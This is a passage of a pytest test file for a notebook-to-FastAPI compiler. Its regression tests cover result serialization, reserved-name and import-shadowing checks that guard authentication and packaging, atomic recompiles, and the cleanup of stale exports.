sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

# raise_server_exceptions=False so this behaves like a real deployment
# (Starlette's ServerErrorMiddleware catching an unhandled exception and
# turning it into a plain 500) instead of TestClient re-raising it into
# this test process.
client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

resp = client.post("/compute_stats", json={{"x": 5}}, headers=headers)
assert resp.status_code == 500, resp.text
assert "compute_stats" in resp.text
assert "not JSON-serializable" in resp.text

print("SYNC_UNSERIALIZABLE_RESULT_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "SYNC_UNSERIALIZABLE_RESULT_E2E_OK" in proc.stdout


def test_compiler_pipeline_sync_endpoint_result_is_run_through_jsonable_encoder(
    tmp_path,
):
    """Mirrors
    test_compiler_pipeline_background_task_result_is_run_through_jsonable_encoder
    for a synchronous endpoint: a type json.dumps alone can't handle (a
    datetime) must still be delivered correctly, converted into JSON-safe
    data rather than merely happening not to break on it.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "import datetime\n\n"
                            "def report(year: int) -> dict:\n"
                            "    return {\n"
                            "        'year': year,\n"
                            "        'generated_on': datetime.date(2024, 1, 1),\n"
                            "    }\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

resp = client.post("/report", json={{"year": 2024}}, headers=headers)
assert resp.status_code == 200, resp.text
assert resp.json() == {{"result": {{"year": 2024, "generated_on": "2024-01-01"}}}}, resp.json()

print("SYNC_JSONABLE_ENCODER_RESULT_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "SYNC_JSONABLE_ENCODER_RESULT_E2E_OK" in proc.stdout


def test_compiler_pipeline_rejects_notebook_function_named_verify_api_key(tmp_path):
    """Confirmed exploitable before this fix: a notebook function named
    verify_api_key rebinds the generated app's own auth-check function at
    module load time, silently disabling API-key authentication for every
    endpoint defined after it. compile_notebook must fail loudly instead
    of producing that app.
    """
    from backend.generator.api_generator import ReservedFunctionNameError

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def verify_api_key() -> dict:\n"
            "    return {'ok': True}\n"
        )
    )

    notebook_path = tmp_path / "reserved.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    with pytest.raises(ReservedFunctionNameError):
        compile_notebook(str(notebook_path), str(output_dir))


def test_compiler_pipeline_accepts_parameters_named_like_pydantic_model_attributes(tmp_path):
    """Parameters named json/schema/copy/dict/validate/model_config/
    model_dump are ordinary in a notebook (`def convert(json)`), but can't be
    Pydantic model fields. They used to be refused outright with a
    ReservedParameterNameError; they now live under an aliased attribute so the
    request body, schema and function call all keep the real name."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "def convert(json: str, schema: int = 2, copy: bool = False, dict: list = [1],\n"
                    "            validate: bool = True, model_config: str = 'm', *, model_dump: int = 5) -> str:\n"
                    "    return f'{json}|{schema}|{copy}|{dict}|{validate}|{model_config}|{model_dump}'\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

assert client.post("/convert", json={{"json": "j"}}, headers=headers).json() == {{"result": "j|2|False|[1]|True|m|5"}}
full = {{"json": "j", "schema": 9, "copy": True, "dict": [3], "validate": False, "model_config": "x", "model_dump": 1}}
assert client.post("/convert", json=full, headers=headers).json() == {{"result": "j|9|True|[3]|False|x|1"}}
# `json` has no default, so it is still required.
assert client.post("/convert", json={{}}, headers=headers).status_code == 422

schema = client.get("/openapi.json").json()["components"]["schemas"]["ConvertRequest"]
assert list(schema["properties"]) == ["json", "schema", "copy", "dict", "validate", "model_config", "model_dump"]
print("RESERVED_PARAM_NAMES_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "RESERVED_PARAM_NAMES_E2E_OK" in proc.stdout


def test_field_name_aliases_reserved_pydantic_names():
    from backend.generator.api_generator import _field_name

    assert _field_name({"name": "json"}) == "p_json"
    assert _field_name({"name": "model_config"}) == "p_model_config"
    assert _field_name({"name": "model_id"}) == "model_id"
    assert _field_name({"name": "_x"}) == "p_x"


def test_compiler_pipeline_allows_a_model_prefixed_parameter_name_that_does_not_collide(
    tmp_path,
):
    """"model_id"/"model_type" and the like are entirely ordinary
    parameter names for this ML/data-tooling-oriented compiler -- only a
    name that collides with a *real* pydantic.BaseModel attribute (see
    RESERVED_PYDANTIC_FIELD_NAMES) is rejected, not every "model_"-
    prefixed name.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def process(model_id: str) -> str:\n"
            "    return model_id\n"
        )
    )

    notebook_path = tmp_path / "not_reserved_param.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    assert (output_dir / "app.py").exists()


def test_compiler_pipeline_rejects_notebook_function_named_evict_expired_tasks(
    tmp_path,
):
    """Confirmed exploitable before this fix: a notebook function named
    _evict_expired_tasks silently overwrote the generated app's own
    module-level helper of that name at import time -- and broke every
    *other* background endpoint's own submission, not just this one's,
    since each one calls this exact now-shadowed name before enqueuing a
    new task. Reproduced directly against a real compiled+running app: a
    completely unrelated `train_model` background endpoint crashed with
    "TypeError: _evict_expired_tasks() missing 1 required positional
    argument" the moment it tried to submit a task, nothing to do with
    train_model's own logic at all. compile_notebook must fail loudly
    instead of producing that app.
    """
    from backend.generator.api_generator import ReservedFunctionNameError

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def _evict_expired_tasks(x: int) -> int:\n"
            "    return x\n\n"
            "def train_model(epochs: int) -> str:\n"
            "    return 'done'\n"
        )
    )

    notebook_path = tmp_path / "reserved_helper.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    with pytest.raises(ReservedFunctionNameError):
        compile_notebook(str(notebook_path), str(output_dir))


def test_compiler_pipeline_leaves_a_previous_successful_compile_untouched_on_failure(
    tmp_path
):
    """Confirmed exploitable before this fix: generate_fastapi_code (and
    the ReservedFunctionNameError it can raise) previously ran *after*
    write_runtime_module and write_requirements had already overwritten
    the runtime module and requirements.txt from a working previous
    compile with content generated from the *failing* notebook -- while
    app.py, the Dockerfile, and .compile_metadata.json were left
    untouched from that previous compile. A failed recompile (e.g. a typo
    that introduces a reserved-name collision) left output_dir in an
    inconsistent state matching neither the old nor the new notebook,
    with app.py expecting functions the runtime module no longer defined.
    """
    from backend.generator.api_generator import ReservedFunctionNameError

    good_notebook = nbformat.v4.new_notebook()
    good_notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(good_notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    runtime_path = output_dir / "runtime" / "notebook_module.py"
    requirements_path = output_dir / "requirements.txt"
    metadata_path = output_dir / ".compile_metadata.json"
    app_path = output_dir / "app.py"

    runtime_before = runtime_path.read_text(encoding="utf-8")
    requirements_before = requirements_path.read_text(encoding="utf-8")
    metadata_before = metadata_path.read_text(encoding="utf-8")
    app_before = app_path.read_text(encoding="utf-8")

    bad_notebook = nbformat.v4.new_notebook()
    bad_notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import json\n\n"
            "def health_check() -> dict:\n    return {}\n"
        )
    )
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(bad_notebook, f)

    with pytest.raises(ReservedFunctionNameError):
        compile_notebook(str(notebook_path), str(output_dir))

    # Every artifact from the previous successful compile must be
    # completely untouched -- not just individually valid, but an exact
    # match for the working app that was there before the failed attempt.
    assert runtime_path.read_text(encoding="utf-8") == runtime_before
    assert requirements_path.read_text(encoding="utf-8") == requirements_before
    assert metadata_path.read_text(encoding="utf-8") == metadata_before
    assert app_path.read_text(encoding="utf-8") == app_before


def test_clear_stale_export_artifacts_removes_openapi_and_sdk_files(tmp_path):

    (tmp_path / "openapi.json").write_text("{}", encoding="utf-8")
    (tmp_path / "openapi.yaml").write_text("{}", encoding="utf-8")
    sdk_dir = tmp_path / "sdk"
    sdk_dir.mkdir()
    (sdk_dir / "python_client.py").write_text("# client", encoding="utf-8")

    clear_stale_export_artifacts(str(tmp_path))

    assert not (tmp_path / "openapi.json").exists()
    assert not (tmp_path / "openapi.yaml").exists()
    assert not sdk_dir.exists()


def test_clear_stale_export_artifacts_is_a_no_op_when_nothing_was_ever_exported(
    tmp_path,
):
    # Must not raise just because there was never a prior export to clear.
    clear_stale_export_artifacts(str(tmp_path))


def test_compiler_pipeline_recompile_clears_a_stale_exported_openapi_and_sdk(
    tmp_path,
):
    """Confirmed exploitable before this fix: POST /api/export-openapi and
    POST /api/export-sdk (and the CLI's export-openapi/export-sdk
    commands) write openapi.json/openapi.yaml/sdk/ straight into
    output_dir, alongside the compiled app -- but recompiling the
    notebook only ever overwrote app.py, the runtime module,
    requirements.txt, and the Dockerfile, leaving any previously exported
    openapi.json/openapi.yaml/sdk/ completely untouched. A caller
    downloading the "compiled app" afterwards (GET /api/download, or GET
    /api/generated/openapi.json) got a schema/SDK describing the
    *previous* compile's endpoints, silently mismatched against the
    app.py sitting right next to it in the same directory.
    """

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    # Simulate a prior POST /api/export-openapi + POST /api/export-sdk
    # against this compile, without actually dynamically importing the
    # compiled app module (which export_openapi_schema does, and which
    # this project's own SDK tests deliberately run out-of-process to
    # avoid caching across tests in the same pytest process -- irrelevant
    # to what's being tested here, which is only whether a recompile
    # clears these files out, not what they contain).
    (output_dir / "openapi.json").write_text(
        json.dumps({"paths": {"/add": {}}}), encoding="utf-8"
    )
    (output_dir / "openapi.yaml").write_text("paths:\n  /add: {}\n", encoding="utf-8")
    sdk_dir = output_dir / "sdk"
    sdk_dir.mkdir()
    (sdk_dir / "python_client.py").write_text(
        "def add(self, payload): ...\n", encoding="utf-8"
    )

    other_notebook = nbformat.v4.new_notebook()
    other_notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def multiply(a: int, b: int) -> int:\n    return a * b\n"
        )
    )
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(other_notebook, f)

    compile_notebook(str(notebook_path), str(output_dir))

    app_source = (output_dir / "app.py").read_text(encoding="utf-8")
    assert "def multiply(" in app_source
    assert "def add(" not in app_source

    # openapi.json is the new compile's own contract, never the previous export's schema.
    assert set(json.loads((output_dir / "openapi.json").read_text(encoding="utf-8"))["paths"]) == {"/multiply"}
    assert not (output_dir / "openapi.yaml").exists()
    assert not sdk_dir.exists()


def test_compiler_pipeline_failed_recompile_leaves_stale_exports_untouched(tmp_path):
    """Mirrors
    test_compiler_pipeline_leaves_a_previous_successful_compile_untouched_on_failure
    for export artifacts specifically: a compile that fails (e.g. a
    reserved-name collision) must leave a previous compile's exported
    openapi.json/sdk/ untouched too, the same as it already leaves
    app.py/requirements.txt/the runtime module untouched -- clearing
    stale exports only makes sense once a new, actually-successful
    compile exists to replace what they described.
    """
    from backend.generator.api_generator import ReservedFunctionNameError

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    openapi_path = output_dir / "openapi.json"
    openapi_path.write_text(json.dumps({"paths": {"/add": {}}}), encoding="utf-8")
    sdk_dir = output_dir / "sdk"
    sdk_dir.mkdir()
    (sdk_dir / "python_client.py").write_text("# client", encoding="utf-8")

    bad_notebook = nbformat.v4.new_notebook()
    bad_notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def health_check() -> dict:\n    return {}\n"
        )
    )
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(bad_notebook, f)

    with pytest.raises(ReservedFunctionNameError):
        compile_notebook(str(notebook_path), str(output_dir))

    assert openapi_path.exists()
    assert sdk_dir.exists()


def test_compiler_pipeline_case_colliding_function_names_get_distinct_models(tmp_path):
    """Confirmed exploitable before this fix: two notebook functions
    differing only by the case of their first letter (e.g. "get_data" and
    "Get_data") produced identically-named Pydantic request model classes,
    so the second class definition silently shadowed the first -- one
    endpoint ended up validating requests against the *other* function's
    fields.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def get_data(query: str) -> dict:\n"
            "    return {'query': query}\n"
        )
    )
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def Get_data(id: int) -> dict:\n"
            "    return {'id': id}\n"
        )
    )

    notebook_path = tmp_path / "collide.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    generated_app = (output_dir / "app.py").read_text(encoding="utf-8")

    ast.parse(generated_app)
    compile(generated_app, "app.py", "exec")

    assert generated_app.count("class Get_dataRequest(BaseModel):") == 1
    assert generated_app.count("class Get_dataRequest_2(BaseModel):") == 1


def test_package_name_for_output_dir_uses_basename(tmp_path, monkeypatch):

    monkeypatch.chdir(tmp_path)  # not the repository's own generated/, which may record a deterministic compile's name
    assert package_name_for_output_dir("generated") == "generated"
    assert package_name_for_output_dir("my_output") == "my_output"
    assert package_name_for_output_dir("build/my_output") == "my_output"


def test_package_name_for_output_dir_rejects_invalid_identifier():

    with pytest.raises(ValueError):
        package_name_for_output_dir("my-output")


def test_package_name_for_output_dir_rejects_python_keyword():

    with pytest.raises(ValueError):
        package_name_for_output_dir("import")


@pytest.mark.parametrize("stdlib_name", ["json", "os", "sys", "time", "re"])
def test_package_name_for_output_dir_rejects_a_standard_library_module_name(
    stdlib_name,
):
    """Confirmed exploitable before this fix: `--output json` (or any
    real standard-library module name) passed this function's own
    isidentifier()/keyword checks fine and compiled without error, but
    the generated app.py's `import json.runtime.notebook_module as
    notebook_module` statement then resolved to the real, already-
    imported stdlib `json` module instead of the locally compiled
    package -- Python's import system finds a standard-library module
    ahead of a same-named package under the working directory. The
    generated app was entirely unusable (`python -m uvicorn json.app:app`
    -- what `serve`, the generated Dockerfile's CMD, and any real
    deployment all run -- failed with "No module named 'json.app'"),
    with the failure only ever surfacing later, disconnected from the
    --output choice that actually caused it.
    """

    with pytest.raises(ValueError, match="standard library module"):
        package_name_for_output_dir(stdlib_name)


def test_package_name_for_output_dir_allows_a_name_that_merely_looks_like_a_builtin():
    """Only real *importable modules* collide this way -- "list"/"dict"/
    "str" are builtin *types*, not modules, so there's no standard-
    library module for `import list.runtime.notebook_module` to
    incorrectly resolve to instead.
    """

    assert package_name_for_output_dir("list") == "list"


@pytest.mark.parametrize("installed_package_name", ["fastapi", "pytest", "httpx"])
def test_package_name_for_output_dir_rejects_an_installed_third_party_package_name(
    installed_package_name,
):
    """Confirmed exploitable before this fix: `--output fastapi` (or any
    other package genuinely `pip install`ed in the compiling environment
    -- fastapi/pytest/httpx are all in this project's own requirements.txt,
    so they're guaranteed present here) passed the isidentifier()/keyword/
    STANDARD_LIBS checks fine and compiled without error, but the
    generated app.py's `import fastapi.runtime.notebook_module` statement
    then resolved to the real, already-installed `fastapi` package
    instead of the locally compiled one -- reproduced against a real
    `python -m uvicorn fastapi.app:app`, which fails outright with
    "Could not import module 'fastapi.app'" since the real package has no
    such submodule. This is the exact same import-shadowing hazard the
    standard-library check above already guards against, just for a
    third-party package instead of one built into the interpreter.
    """

    with pytest.raises(ValueError, match="already-installed"):
        package_name_for_output_dir(installed_package_name)


def test_package_name_for_output_dir_allows_a_name_with_no_installed_package():
    """A name that isn't a standard-library module and isn't an installed
    third-party package either has nothing real for
    `import <name>.runtime.notebook_module` to incorrectly resolve to, so
    it's allowed through exactly as before.
    """

    assert (
        package_name_for_output_dir("definitely_not_an_installed_package_xyz")
        == "definitely_not_an_installed_package_xyz"
    )


def test_package_name_for_output_dir_does_not_flag_this_tools_own_prior_output_dirs(tmp_path, monkeypatch):
    """A directory this tool itself already compiled into (e.g.
    "generated", the documented default) is a real, on-disk Python
    package the moment it exists -- but it was never `pip install`ed, so
    it must not trip the installed-third-party-package check above. Using
    importlib.util.find_spec (which also matches local, non-installed
    directories) instead of importlib.metadata.packages_distributions()
    would have made this tool's own default --output start failing the
    very first time it was reused for a second compile.
    """

    # in a scratch directory: the repository's own generated/ may hold a deterministic compile's recorded name
    monkeypatch.chdir(tmp_path)
    for name in ("generated", "test_generated"):
        os.makedirs(name)
    assert package_name_for_output_dir("generated") == "generated"
    assert package_name_for_output_dir("test_generated") == "test_generated"


def test_this_tools_own_package_name_is_backend():
    """Sanity check on the constant itself: derived from __name__
    ("backend.compiler") rather than hardcoded, so it can't drift if this
    package is ever renamed -- but the collision check below is only
    meaningful if it actually resolves to the real package name.
    """

    assert THIS_TOOLS_OWN_PACKAGE_NAME == "backend"


def test_package_name_for_output_dir_rejects_this_tools_own_package_name():
    """Confirmed exploitable before this fix: `--output backend` passed
    the isidentifier()/keyword/STANDARD_LIBS/installed-third-party-package
    checks fine (this project was never `pip install`ed, so
    importlib.metadata.packages_distributions() has no metadata for
    "backend" at all -- the identical reason this tool's own prior
    --output dirs like "generated" are deliberately allowed through) and
    compiled without error -- but the generated app.py's `import
    backend.runtime.notebook_module` statement would then resolve to this
    tool's own real "backend" package instead of the locally compiled
    one. Unlike an ordinary already-installed third-party package, this
    collision isn't merely possible: backend/compiler.py (the module
    performing this very check) is part of the "backend" package, so it
    is unconditionally already imported in every single invocation of
    this tool.
    """

    with pytest.raises(ValueError, match="this tool's own top-level package"):
        package_name_for_output_dir("backend")


def test_compiler_pipeline_rejects_output_dir_colliding_with_this_tools_own_package(
    tmp_path,
):
    """End-to-end confirmation that compile_notebook itself -- not just
    the package_name_for_output_dir helper in isolation -- refuses to
    compile into an --output directory named "backend", and does so
    before writing anything.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "backend"

    with pytest.raises(ValueError, match="this tool's own top-level package"):
        compile_notebook(str(notebook_path), str(output_dir))

    assert not (output_dir / "app.py").exists()


def test_functions_used_as_decorators_are_not_exposed_as_endpoints(tmp_path):
    """A decorator helper (`def deco(fn)`) used by `@deco` elsewhere in the
    notebook used to become POST /deco, whose `fn` can never be a JSON value
    -- every call 500ed. Dotted decorators don't count."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import functools\n"
            "def deco(fn):\n    return fn\n"
            "def tagged(label):\n    return deco\n"
            "@deco\ndef plain(n: int) -> int:\n    return n\n"
            "@tagged('x')\ndef labelled(n: int) -> int:\n    return n\n"
            "@functools.lru_cache(maxsize=None)\ndef cached(n: int) -> int:\n    return n\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)
    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    app_source = (output_dir / "app.py").read_text(encoding="utf-8")
    assert '"/plain"' in app_source and '"/labelled"' in app_source
    assert '"/cached"' in app_source
    assert '"/deco"' not in app_source and '"/tagged"' not in app_source

    # Builtin/imported decorators are not "private functions" the notebook defines.
    from backend.compiler import _extract_private_function_names
    cells = [
        "class C:\n    @classmethod\n    def m(cls): ...\n    @property\n    def p(self): ...\n",
        "def deco(fn):\n    return fn\n@deco\ndef f(): ...\n",
    ]
    assert _extract_private_function_names(cells) == {"deco"}

    with pytest.raises(ValueError, match="used as a decorator"):
        compile_notebook(
            str(notebook_path), str(tmp_path / "other"), only=["deco"]
        )


def test_pandas_io_calls_add_the_optional_engine_packages_to_requirements(tmp_path):
    """`pd.read_excel` / `to_parquet` need openpyxl / pyarrow, which pandas
    does not install and the notebook never imports -- the container
    crashed at the first call with "Missing optional dependency"."""
    from backend.compiler import extract_third_party_imports

    cells = [
        "import pandas as pd\n"
        "def f(p: str) -> int:\n"
        "    df = pd.read_excel(p)\n"
        "    df.to_parquet('x.parquet')\n"
        "    return len(df)\n"
    ]
    assert {"openpyxl", "pyarrow"} <= set(extract_third_party_imports(cells))
    assert "lxml" not in extract_third_party_imports(cells)

    # Not pandas, or no matching call: nothing is added.
    assert "openpyxl" not in extract_third_party_imports(
        ["def read_excel(p):\n    return p\nread_excel('x')\n"]
    )
    assert "openpyxl" not in extract_third_party_imports(
        ["import pandas as pd\ndf = pd.read_csv('x')\n"]
    )


def test_compiler_pipeline_explains_an_output_path_that_is_a_file(tmp_path):
    """`--output notes.txt` surfaced as a bare "[Errno 17] File exists"."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell("def add(a: int, b: int) -> int:\n    return a + b\n")
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_file = tmp_path / "notes"
    output_file.write_text("mine", encoding="utf-8")

    with pytest.raises(ValueError, match="is a file, not a directory"):
        compile_notebook(str(notebook_path), str(output_file))

    assert output_file.read_text(encoding="utf-8") == "mine"


def test_compiler_pipeline_rejects_output_dir_colliding_with_an_installed_package(
    tmp_path,
):
    """End-to-end confirmation that compile_notebook itself -- not just
    the package_name_for_output_dir helper in isolation -- refuses to
    compile into an --output directory whose basename shadows an
    installed package, and does so before writing anything.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "fastapi"

    with pytest.raises(ValueError, match="already-installed"):
        compile_notebook(str(notebook_path), str(output_dir))

    # The collision is rejected before anything is actually written --
    # only the (empty) output directory itself may exist, from
    # compile_notebook_to_api's own os.makedirs call that precedes the
    # package-name check.
    assert not (output_dir / "app.py").exists()


def test_compiler_pipeline_respects_custom_output_dir(tmp_path):
    """The --output flag is documented as configurable (it has a CLI flag
    with a default), but write_runtime_module used to hardcode
    "generated/runtime/..." regardless of output_dir while the generated
    app.py always imported the fixed name "generated" -- so any non-
    default --output directory produced files in the wrong place with an
    import that could never resolve them.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n"
            "    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "my_custom_output"

    compile_notebook(str(notebook_path), str(output_dir))

    # The runtime module must live under the actual output directory, not
    # the old hardcoded "generated/runtime/" path.
    assert (output_dir / "runtime" / "notebook_module.py").exists()

    generated_app = (output_dir / "app.py").read_text(encoding="utf-8")
    ast.parse(generated_app)
    assert "import my_custom_output.runtime.notebook_module" in generated_app

    dockerfile = (output_dir / "Dockerfile").read_text(encoding="utf-8")
    assert "COPY . my_custom_output/" in dockerfile
    assert "uvicorn my_custom_output.app:app" in dockerfile


def test_compiler_pipeline_custom_output_dir_actually_runs(tmp_path):
    """Static checks confirm the generated files are consistent with each
    other; this drives a real request through the compiled app with a
    custom --output directory to confirm it actually imports and runs,
    not just that the generated source text looks right. Run in a fresh
    subprocess/cwd since the generated package name and its import must
    be resolved by a real Python import machinery run from the directory
    compilation happened in.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def add(a: int, b: int) -> int:\n"
                            "    return a + b\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "my_custom_output")

from my_custom_output.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
resp = client.post(
    "/add",
    json={{"a": 2, "b": 3}},
    headers={{"X-API-Key": "notebook-to-api-dev-key"}},
)
assert resp.status_code == 200, resp.text
assert resp.json() == {{"result": 5}}, resp.json()
print("CUSTOM_OUTPUT_DIR_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "CUSTOM_OUTPUT_DIR_E2E_OK" in proc.stdout


def test_standard_libs_covers_common_stdlib_modules_beyond_the_old_hardcoded_list():
    """The old STANDARD_LIBS was a hand-picked set of 12 names, missing
    the vast majority of the standard library. Any notebook using one of
    the missed modules got it written into requirements.txt as if it were
    a third-party PyPI package -- and for some names (e.g. "asyncio"),
    PyPI has an unrelated real package that pip actually installs,
    shadowing the built-in module.
    """

    commonly_missed = {
        "asyncio", "random", "logging", "subprocess", "csv", "sqlite3",
        "uuid", "hashlib", "threading", "shutil", "glob", "base64",
        "enum", "dataclasses", "copy", "pickle", "warnings", "traceback",
        "inspect", "urllib", "string", "decimal", "tempfile", "io",
    }

    assert commonly_missed <= STANDARD_LIBS


def test_standard_libs_does_not_exclude_third_party_packages():

    third_party = {"pandas", "numpy", "requests", "sklearn", "fastapi"}

    assert not (third_party & STANDARD_LIBS)


def test_compiler_pipeline_excludes_stdlib_modules_from_requirements(tmp_path):

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import asyncio\n"
            "import random\n"
            "import pandas as pd\n\n"
            "def compute(x: int) -> int:\n"
            "    return x\n"
        )
    )

    notebook_path = tmp_path / "stdlib_imports.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    requirements = (output_dir / "requirements.txt").read_text(
        encoding="utf-8"
    )
    # Dependencies are pinned to "name==version" when the compiling
    # environment has the package installed (see
    # test_requirements_pins_installed_dependency_versions), so a
    # dependency line no longer necessarily equals the bare package name.
    dep_names = {line.split("==")[0] for line in requirements.split()}

    assert "asyncio" not in dep_names
    assert "random" not in dep_names
    assert "pandas" in dep_names


def test_compiler_pipeline_maps_a_dangerously_ambiguous_import_to_its_real_pypi_name(
    tmp_path,
):
    """Confirmed missing before this fix: PyPI hosts a real, unrelated,
    unofficial package under the bare import name "dotenv" -- unmapped,
    requirements.txt listed "dotenv" itself, and `pip install -r
    requirements.txt` in the generated Dockerfile's build would silently
    install the *wrong* package instead of python-dotenv, the one the
    notebook actually needs.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "from dotenv import load_dotenv\n\n"
            "def get_config() -> dict:\n"
            "    return {}\n"
        )
    )

    notebook_path = tmp_path / "dotenv_import.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
